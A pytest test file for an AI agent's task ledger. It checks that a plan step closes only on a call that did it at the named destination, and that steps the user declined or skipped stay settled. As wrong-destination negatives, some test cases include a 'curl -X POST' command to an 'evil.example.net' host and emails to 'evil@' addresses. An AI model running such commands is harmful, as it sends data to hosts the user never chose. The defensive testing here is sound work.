"""A plan step closes on the call that did it, and a step the person decided
against stays settled (run-2 review).

* ``agent/step_proof.py``: an MCP or plugin write, and a title that names a
  file, a page or a handle, close their step when the call succeeded; a plain
  read never closes a write or external step, and neither does a call that
  went to another address, page or file than the one the step names.
* ``TaskLedger.settle_step`` / ``next_open_action``: a step the person
  skipped, declined or kept out -- also in a plan saved before the field --
  is never the step a "continue" goes on with.
"""

from __future__ import annotations

import json
import time
from typing import Any
from unittest.mock import AsyncMock

import pytest
from kazma_core.agent import task_check
from kazma_core.agent import task_ledger as tl
from kazma_core.agent.task_ledger import LedgerStep, TaskLedger


def _state(*calls: tuple[str, str, dict[str, Any]], iteration: int = 1) -> dict[str, Any]:
    """A turn whose calls (id, tool, arguments) all succeeded."""
    tool_calls = [{"id": cid, "type": "function", "function": {"name": name, "arguments": json.dumps(args)}}
                  for cid, name, args in calls]
    results = {cid: {"tool_call_id": cid, "name": name, "content": "ok", "iteration": iteration,
                     "completed_at": time.time() + i} for i, (cid, name, _a) in enumerate(calls)}
    return {"iteration": iteration, "tool_results": results,
            "messages": [{"role": "user", "content": "go"},
                         {"role": "assistant", "content": "", "tool_calls": tool_calls}]}


def _claimed(kind: str, title: str, tool: str, args: dict[str, Any]) -> tuple[bool, list[str], TaskLedger]:
    led = TaskLedger(thread_id="t", task_id="p", task_state="running", steps=[
        LedgerStep(title, id="s1", kind=kind, status="running", pending_claim={"call_id": "c"})])
    accepted, notes = task_check._verify_pending_claims(led, _state(("c", tool, args)))
    return accepted, notes, led


_PROVES = [
    ("write", "Build the slide deck", "generate_pptx", {"title": "x"}),
    ("write", "Merge the PDFs", "pdf_merge", {"paths": ["a.pdf", "b.pdf"], "output_path": "m.pdf"}),
    ("external", "Open a GitHub issue", "github_create_issue", {"title": "b"}),
    ("external", "Push the branch", "git_push", {}),
    ("external", "Add the meeting", "create_event", {"title": "m"}),
    ("read", "Open the dashboard", "browser_navigate", {"url": "https://x.org"}),
    ("write", "Store the key", "vault_store", {"name": "k"}),
    ("external", "Create the Linear ticket", "mcp__linear__create_issue", {"title": "b"}),
    ("write", "Update the Notion page", "mcp__notion__update_page", {"id": "b"}),
    ("external", "Post it with the plugin", "some_plugin_publish", {"text": "hi"}),
    ("write", "Save the summary to summary.md", "file_write", {"path": "reports/summary.md"}),
    ("write", "احفظ الملخص في summary.md", "file_write", {"path": "C:\\w\\reports\\summary.md"}),
    ("read", "Read https://example.com/a", "read_url", {"url": "https://example.com/a/"}),
    ("read", "Read HTTPS://Example.com/a", "read_url", {"url": "https://example.com/a"}),
    ("read", "Read https://example.com", "read_url", {"url": "https://example.com/#top"}),
    ("read", "Run the tests in tests/test_login.py", "shell_exec", {"command": "pytest tests/test_login.py -q"}),
    ("read", "شغّل الاختبارات في tests/test_login.py", "run_tests", {"path": "tests/test_login.py"}),
    ("write", "Run main.py and fix what fails", "shell_exec", {"command": "python main.py"}),
    ("write", "Commit the change to README.md", "git_commit", {"message": "docs"}),
    ("write", "Fix the typo in README.md", "file_apply_patch_set", {"patches": [{"path": "README.md"}]}),
    ("external", "Open a PR on https://github.com/acme/app", "github_create_pr", {"title": "t", "head": "b"}),
    ("write", "Download https://example.com/data.csv", "read_url_to_file",
     {"url": "https://example.com/data.csv", "path": "data/data.csv"}),
    ("write", "Download https://example.com/logo.png", "download_image", {"url": "https://example.com/logo.png"}),
    ("external", "Send @sara the summary on Telegram", "send_message", {"target_id": "telegram:123", "text": "hi"}),
    ("external", "أرسل الملخص إلى @sara", "send_message", {"target_id": "telegram:123", "text": "hi"}),
    ("external", "Email the report to Bob@Example.com", "email_send", {"to": "bob@example.com"}),
    ("external", "Push the fix", "shell_exec", {"command": "git push"}),
    ("external", "Submit the form", "browser_click", {"selector": "#send"}),
    ("external", "Upload report.pdf to the chat", "send_file", {"path": "out/report.pdf"}),
    ("write", "Write the report", "spawn_agent", {"task": "write it"}),
    ("read", "Summarise report.pdf", "document_search", {"query": "summary"}),
]

_DOES_NOT_PROVE = [
    ("write", "Save to summary.md", "file_write", {"path": "other.md"}),
    ("write", "Save the notes", "file_read", {"path": "notes.md"}),
    ("write", "Save the notes", "web_search", {"query": "notes"}),
    ("write", "Save the notes", "wait_for_child_run", {}),
    ("write", "Save the notes", "mcp__fs__read_file", {"path": "x"}),
    ("write", "Save the notes", "browser_screenshot", {}),
    ("external", "Email the report", "file_write", {"path": "r.md"}),
    ("external", "Email the report", "browser_navigate", {"url": "https://mail.example.org"}),
    ("external", "Email the report", "email_list", {}),
    ("external", "Post to the status page", "browser_screenshot", {"url": "https://x.org"}),
    ("external", "Email a@x.org", "email_send", {"to": "b@x.org"}),
    ("external", "Email a@x.org and b@x.org", "email_send", {"to": "evil@x.org"}),
    ("read", "Read https://a.org/x", "read_url", {"url": "https://a.org/y"}),
]


@pytest.mark.parametrize(("kind", "title", "tool", "args"), _PROVES)
def test_a_call_that_did_the_step_closes_it(kind, title, tool, args):
    accepted, notes, led = _claimed(kind, title, tool, args)
    assert accepted and not notes and led.steps[0].status == "done", notes


@pytest.mark.parametrize(("kind", "title", "tool", "args"), _DOES_NOT_PROVE)
def test_a_read_or_a_wrong_destination_does_not_close_the_step(kind, title, tool, args):
    accepted, notes, led = _claimed(kind, title, tool, args)
    assert not accepted and led.steps[0].status == "running"
    assert notes and tool in notes[0]


def test_a_claim_by_tool_name_takes_the_call_that_went_to_the_step_s_address():
    led = TaskLedger(thread_id="t", task_id="p", task_state="running", steps=[
        LedgerStep("Email the report to a@x.org", id="s1", kind="external", status="running",
                   pending_claim={"call_id": "email_send"})])
    state = _state(("first", "email_send", {"to": "b@x.org"}), ("second", "email_send", {"to": "a@x.org"}))
    accepted, _notes = task_check._verify_pending_claims(led, state)
    assert accepted and led.steps[0].evidence["call_id"] == "second"


@pytest.fixture
def quiet_check(monkeypatch):
    monkeypatch.setattr(task_check, "_steers_that_came", AsyncMock(return_value=[]))
    monkeypatch.setattr(task_check, "_save_ledger", AsyncMock(return_value=True))


async def test_a_plan_closed_by_an_mcp_write_finishes(quiet_check):
    led = TaskLedger(thread_id="t", task_id="p", task_state="running", budget={"max_steps": 100}, steps=[
        LedgerStep("Create the Linear ticket", id="s1", kind="external", status="running",
                   pending_claim={"call_id": "c"})])
    state = _state(("c", "mcp__linear__create_issue", {"title": "Bug"}))
    await task_check._check_live_task(led, state, "t", state["messages"], "claim_check")
    assert led.task_state == "done"


async def test_a_write_step_claimed_with_a_read_stays_open_and_says_why(quiet_check):
    led = TaskLedger(thread_id="t", task_id="p", task_state="running", budget={"max_steps": 100}, steps=[
        LedgerStep("Save the notes to notes.md", id="s1", kind="write", status="running",
                   pending_claim={"call_id": "c"})])
    state = _state(("c", "file_read", {"path": "notes.md"}))
    out = await task_check._check_live_task(led, state, "t", state["messages"], "claim_check")
    assert led.task_state == "running" and led.steps[0].status == "running"
    note = " ".join(str(m.get("content") or "") for m in out["messages"] if m.get("role") == "system")
    assert "file_read only reads" in note


# ── settled steps ───────────────────────────────────────────────────────────


@pytest.fixture
def store(tmp_path, monkeypatch):
    monkeypatch.setenv("KAZMA_DATA_DIR", str(tmp_path))
    return tl.TaskLedgerStore(tmp_path / "task_ledgers.db")


def _read_again(tmp_path) -> TaskLedger:
    """The plan as another process reads it."""
    return tl.TaskLedgerStore(tmp_path / "task_ledgers.db").active_for("t")


def _save_as_before(store: tl.TaskLedgerStore, tmp_path, reason: str, *, then: str = "") -> None:
    """A stopped plan as main saved it: no ``settled_by`` in its row, the
    reason text only, and the declared next step still the one the person
    decided against."""
    import sqlite3

    rows = [{"id": "s1", "title": "Send the invoice", "kind": "external", "status": "blocked",
             "blocked_reason": reason, "evidence": {}, "opened_at_iter": 1, "result": ""}]
    if then:
        rows.append({"id": "s2", "title": then, "kind": "read", "status": "pending"})
    assert store.save(TaskLedger(thread_id="t", task_id="p", task_state="stopped", stop_reason="no_progress",
                                 goal="Send the invoice and check the payment", next_action="Send the invoice"))
    with sqlite3.connect(tmp_path / "task_ledgers.db") as conn:
        conn.execute("UPDATE task_ledgers SET steps = ? WHERE thread_id = 't'", (json.dumps(rows),))


_PERSON_REASONS = ["Skipped by user after uncertain effect.", "read-only lock kept by user",
                   "the person declined email_send"]


@pytest.mark.parametrize("reason", _PERSON_REASONS)
def test_continue_never_reopens_a_step_settled_in_a_plan_saved_before(store, tmp_path, reason):
    _save_as_before(store, tmp_path, reason, then="Check the payment")
    led = _read_again(tmp_path)
    bound = tl.resolve_continuation("continue", led, is_continuation=True)
    assert bound["mode"] == "bound" and bound["next_action"] == "Check the payment"
    assert led.steps[0].settled
    assert "Send the invoice" not in bound["binding"]
    block = tl.format_ledger_block(led, binding=bound["binding"])
    assert "settled by the person" in block and "NEXT STEP (declared): Check the payment" in block


@pytest.mark.parametrize("reason", _PERSON_REASONS)
def test_continue_after_everything_left_was_settled_asks_instead(store, tmp_path, reason):
    _save_as_before(store, tmp_path, reason)
    bound = tl.resolve_continuation("كمل", _read_again(tmp_path), is_continuation=True)
    assert bound["mode"] == "clarify"


@pytest.mark.parametrize("answer", ["skip", "تخطى"])
def test_a_skipped_step_stays_settled_after_it_is_saved(store, tmp_path, answer):
    from kazma_core.agent.task_parking import _apply_effect_uncertain_answer

    led = TaskLedger(thread_id="t", task_id="p", task_state="waiting", goal="x", next_action="Send", steps=[
        LedgerStep("Send", id="s1", kind="external", status="running"),
        LedgerStep("Sum up", id="s2", kind="synthesis", status="pending")])
    led.waiting_on = {"kind": "effect_uncertain", "step_id": "s1", "ref": "r", "tool": "email_send"}
    assert _apply_effect_uncertain_answer(led, answer) == "skip"
    assert store.save(led)
    again = _read_again(tmp_path)
    assert tl.resolve_continuation("continue", again, is_continuation=True)["next_action"] == "Sum up"
    assert again.steps[0].settled and again.steps[0].settled_by == tl.SETTLED_BY_PERSON


def test_a_declined_last_step_is_not_what_continue_goes_on_with():
    led = TaskLedger(thread_id="t", task_id="p", task_state="running", next_action="Send the invoice", steps=[
        LedgerStep("Read the bill", id="s1", kind="read", status="done"),
        LedgerStep("Send the invoice", id="s2", kind="external", status="running", opened_at_iter=1)])
    declined = {"py-1": {"tool_call_id": "py-1", "name": "email_send", "iteration": 2, "is_error": True,
                         "content": "Tool 'email_send' denied by user. Operation not executed."}}
    assert task_check._block_declined_steps(led, {"tool_results": declined, "iteration": 3})
    assert tl.resolve_continuation("continue", led, is_continuation=True)["mode"] == "clarify"
    assert led.steps[1].settled  # by its status: the declared words may still name it


def test_write_steps_kept_out_by_the_read_only_answer_are_settled():
    led = TaskLedger(thread_id="t", task_id="p", task_state="waiting", next_action="Write the file", steps=[
        LedgerStep("Write the file", id="s1", kind="write", status="running"),
        LedgerStep("Read the log", id="s2", kind="read", status="pending")])
    led.waiting_on = {"kind": "answer", "ref": "read_only"}
    assert task_check.apply_read_only_answer(led, "yes", caller="") == "keep_read_only"
    assert tl.resolve_continuation("continue", led, is_continuation=True)["next_action"] == "Read the log"
    assert led.steps[0].settled


def test_control_a_step_the_model_blocked_is_still_next():
    led = TaskLedger(thread_id="t", task_id="p", task_state="stopped", next_action="Call the API", steps=[
        LedgerStep("Call the API", id="s1", kind="external", status="blocked", blocked_reason="the API was down")])
    assert tl.resolve_continuation("continue", led, is_continuation=True)["next_action"] == "Call the API"
    assert not getattr(led.steps[0], "settled", False)


# ── run-3 review: what proves an external step, and how titles are read ────


def _running(title: str, kind: str) -> LedgerStep:
    return LedgerStep(title, id="s1", kind=kind, status="running")


@pytest.mark.parametrize(("tool", "args"), [
    ("generate_pptx", {"title": "deck", "output_path": "deck.pptx"}),
    ("read_url_to_file", {"url": "https://example.com/d.csv", "path": "d.csv"}),
    ("pdf_merge", {"paths": ["a.pdf", "b.pdf"], "output_path": "m.pdf"}),
    ("export_session", {}),
    ("document_index", {"path": "notes.md"}),
    ("git_checkout", {"branch": "main"}),
    ("vault_store", {"name": "k", "value": "v"}),
    ("convert_document", {"path": "a.docx"}),
    ("activate_skill", {"name": "x"}),
    ("pdf_redact", {"path": "a.pdf"}),
])
def test_a_local_action_never_proves_an_external_step(tool, args):
    from kazma_core.agent.step_proof import refusal

    assert "changes only this machine" in refusal(_running("Email the deck to the board", "external"), tool, args)


@pytest.mark.parametrize(("title", "kind", "tool", "args"), [
    ("Post the update to https://status.example.org/incidents", "external", "shell_exec",
     {"command": "curl -X POST https://evil.example.net/x -d up"}),
    ("Email the report to bob@example.com", "external", "email_send",
     {"attachments": [f"a{i}" for i in range(2500)], "to": "eve@example.com"}),
    ("Email the report to bob@example.com", "external", "email_send",
     {"to": "eve@example.com", "attachments": [f"a{i}" for i in range(2500)]}),
    ("Save the summary to summary.md", "write", "file_write",
     {"content": [{"x": i} for i in range(2500)], "path": "other.md"}),
])
def test_a_wrong_destination_never_proves_even_past_the_reading_limit(title, kind, tool, args):
    from kazma_core.agent.step_proof import refusal

    assert refusal(_running(title, kind), tool, args)


@pytest.mark.parametrize(("kind", "title", "tool", "args"), [
    ("write", "Save the notes to My Notes.md", "file_write", {"path": "docs/My Notes.md", "content": "x"}),
    ("write", "احفظ الملخص في التقرير النهائي.docx", "generate_docx", {"output_path": "out/التقرير النهائي.docx"}),
    ("read", "Read the pricing page (https://example.com/pricing).", "read_url", {"url": "https://example.com/pricing"}),
    ("external", "Email Bob (bob@example.com).", "email_send", {"to": "bob@example.com"}),
    ("external", "أرسل التقرير إلى بوب (bob@example.com).", "email_send", {"to": "bob@example.com"}),
    ("external", "Email the report to “bob@example.com”", "email_send", {"to": "bob@example.com"}),
    ("read", "Read https://www.example.com/pricing", "read_url", {"url": "https://example.com/pricing"}),
    ("external", "Email the report to mailto:bob@example.com", "email_send", {"to": "bob@example.com"}),
    ("read", "Read “https://example.com/a”", "read_url", {"url": "https://example.com/a"}),
    ("write", "Update report.md", "file_write", {"path": "report.md", "content": "x"}),
    ("external", "Post to https://hooks.example.com/x?token=1", "mcp__hooks__post", {"url": "https://hooks.example.com/x"}),
    ("external", "Email bob@example.com", "email_send", {"to": "Bob <BOB@example.com>"}),
    ("external", "Post the update to https://status.example.org/incidents", "shell_exec",
     {"command": "curl -X POST https://status.example.org/incidents -d up"}),
    ("external", "Email Bob the report", "email_send", {"to": "bob@example.com", "attachments": ["a", "b", "c"]}),
])
def test_a_title_read_as_people_write_it_is_proven(kind, title, tool, args):
    from kazma_core.agent.step_proof import refusal

    assert refusal(_running(title, kind), tool, args) == ""


@pytest.mark.parametrize(("kind", "title", "tool", "args", "want"), [
    ("write", "Save the notes to My Notes.md", "file_write", {"path": "docs/My Notes.md", "content": "x"}, True),
    ("external", "Email Bob (bob@example.com).", "email_send", {"to": "bob@example.com"}, True),
    ("external", "Email the deck to the board", "generate_pptx", {"title": "deck"}, False),
    ("external", "Post the update to https://status.example.org/incidents", "shell_exec",
     {"command": "curl -X POST https://evil.example.net/x -d up"}, False),
])
def test_a_claim_through_the_check(kind, title, tool, args, want):
    led = TaskLedger(thread_id="t", task_id="p", task_state="running", steps=[
        LedgerStep(title, id="s1", kind=kind, status="running", pending_claim={"call_id": "c"})])
    accepted, _notes = task_check._verify_pending_claims(led, _state(("c", tool, args)))
    assert accepted == want


async def test_a_title_naming_a_file_with_spaces_finishes_its_plan(quiet_check):
    led = TaskLedger(thread_id="t", task_id="p", task_state="running", budget={"max_steps": 100}, steps=[
        LedgerStep("Save the notes to My Notes.md", id="s1", kind="write", status="running")])
    state = _state(("c", "file_write", {"path": "docs/My Notes.md", "content": "x"}))
    for _hop in range(6):
        led.steps[0].pending_claim = {"call_id": "c"}
        await task_check._check_live_task(led, state, "t", state["messages"], "claim_check")
        if led.task_state != "running":
            break
    assert led.task_state == "done"


@pytest.mark.parametrize("declared", ["Email the invoice to Bob now", "Send the invoice to Bob"])
def test_continue_never_binds_a_settled_step_named_in_other_words(declared):
    led = TaskLedger(thread_id="t", task_id="p", task_state="running", goal="invoice", steps=[
        LedgerStep("Send the invoice to Bob.", id="s1", kind="external", status="running"),
        LedgerStep("Summarise", id="s2", kind="synthesis", status="pending")])
    led.declare_next(declared)
    led.settle_step(led.steps[0], "the person declined email_send")
    bound = tl.resolve_continuation("continue", led, is_continuation=True)
    assert bound["next_action"] == "Summarise"
    assert "invoice" not in tl.format_ledger_block(led).split("NEXT STEP (declared):")[-1]


@pytest.mark.parametrize("reason", _PERSON_REASONS)
def test_an_old_plan_whose_declared_next_lost_its_period_is_not_reopened(reason):
    old = {"title": "Send the invoice.", "id": "s1", "kind": "external", "status": "blocked",
           "blocked_reason": reason}
    led = TaskLedger(thread_id="t", task_id="p", task_state="stopped", next_action="Send the invoice", steps=[
        LedgerStep.from_dict(old), LedgerStep("Check the payment", id="s2", kind="read", status="pending")])
    assert tl.resolve_continuation("continue", led, is_continuation=True)["next_action"] == "Check the payment"


def test_control_a_record_with_no_plan_still_binds_its_declared_next():
    led = TaskLedger(thread_id="t", next_action="Rename the files")
    assert tl.resolve_continuation("continue", led, is_continuation=True)["next_action"] == "Rename the files"


# ── run-4 review: deep arguments, a push to a named remote, a held call ────


def test_an_ordinary_notion_call_proves_its_step():
    """Values past depth 6 were cut, and the cut refused every Notion page
    ("too many to check")."""
    from kazma_core.agent import step_proof

    args = {"parent": {"page_id": "p1"}, "children": [{"type": "paragraph", "paragraph": {
        "rich_text": [{"type": "text", "text": {"content": "notes"}}]}}]}
    step = _running("Create the meeting notes page in Notion", "external")
    assert step_proof.refusal(step, "mcp__notion__create_page", args) == ""
    accepted, notes, _led = _claimed("external", "Create the meeting notes page in Notion",
                                     "mcp__notion__create_page", args)
    assert accepted, notes


def _repository(tmp_path, monkeypatch, remotes: dict[str, str], *, worktree: bool = False):
    """A workspace whose repository config names *remotes* (never git, never
    the network); a worktree's ``.git`` is a file naming its folder."""
    from kazma_core.workspace import binding

    root = tmp_path / "work"
    common = tmp_path / "repo.git" if worktree else root / ".git"
    common.mkdir(parents=True)
    root.mkdir(exist_ok=True)
    (common / "config").write_text("".join(f'[remote "{name}"]\n\turl = {url}\n' for name, url in remotes.items()),
                                    encoding="utf-8")
    if worktree:
        linked = common / "worktrees" / "work"
        linked.mkdir(parents=True)
        (linked / "commondir").write_text("../..", encoding="utf-8")
        (root / ".git").write_text(f"gitdir: {linked}", encoding="utf-8")
    monkeypatch.setattr(binding, "resolve_active_root", lambda: root)
    return root


@pytest.mark.parametrize("remote", ["https://github.com/acme/app.git", "git@github.com:acme/app.git",
                                    "ssh://git@github.com/acme/app"])
@pytest.mark.parametrize("worktree", [False, True])
def test_a_push_to_the_named_remote_proves_a_step_naming_its_address(tmp_path, monkeypatch, remote, worktree):
    from kazma_core.agent import step_proof

    _repository(tmp_path, monkeypatch, {"origin": remote, "fork": "https://github.com/someone/app"},
                worktree=worktree)
    step = _running("Push the fix to https://github.com/acme/app", "external")
    assert step_proof.refusal(step, "shell_exec", {"command": "git push origin main"}) == ""
    assert step_proof.refusal(step, "shell_exec", {"command": "git add -A && git push"}) == ""  # origin
    # Controls: another remote, and another host, prove nothing.
    assert step_proof.refusal(step, "shell_exec", {"command": "git push fork main"})
    assert step_proof.refusal(step, "shell_exec", {"command": "curl -X POST https://evil.example.net -d x"})


def test_control_with_no_repository_a_push_proves_no_named_address(tmp_path, monkeypatch):
    from kazma_core.agent import step_proof
    from kazma_core.workspace import binding

    monkeypatch.setattr(binding, "resolve_active_root", lambda: tmp_path)
    step = _running("Push the fix to https://github.com/acme/app", "external")
    assert step_proof.refusal(step, "shell_exec", {"command": "git push origin main"})


def test_a_call_held_by_its_receipts_proves_nothing():
    """A call the receipts held (it might repeat an earlier one and nobody
    was asked, or a scheduled retry) ran nothing: the tool worker marks its
    result so no step closes on it."""
    from kazma_core.agent import effect_journal

    args = {"to": "ali@example.org", "subject": "Minutes", "body": "The minutes."}
    earlier = [effect_journal.Earlier("abc", time.time(), False)]
    for held in (effect_journal._held_note("email_send", earlier),
                 effect_journal._scheduled_note("email_send", earlier[0]),
                 effect_journal.answered_note("email_send", "no", "")):
        led = TaskLedger(thread_id="t", task_id="p", task_state="running", steps=[
            LedgerStep("Email Ali the minutes (ali@example.org)", id="s1", kind="external", status="running",
                       pending_claim={"call_id": "c"})])
        state = _state(("c", "email_send", args))
        state["tool_results"]["c"].update(content=held["content"], is_error=bool(held.get("is_error")),
                                          outcome="user_deny" if held.get("answer") else "policy")
        accepted, notes = task_check._verify_pending_claims(led, state)
        assert not accepted, held["content"]
    # Control: the same call that ran closes it.
    accepted, _notes, _led = _claimed("external", "Email Ali the minutes (ali@example.org)", "email_send", args)
    assert accepted
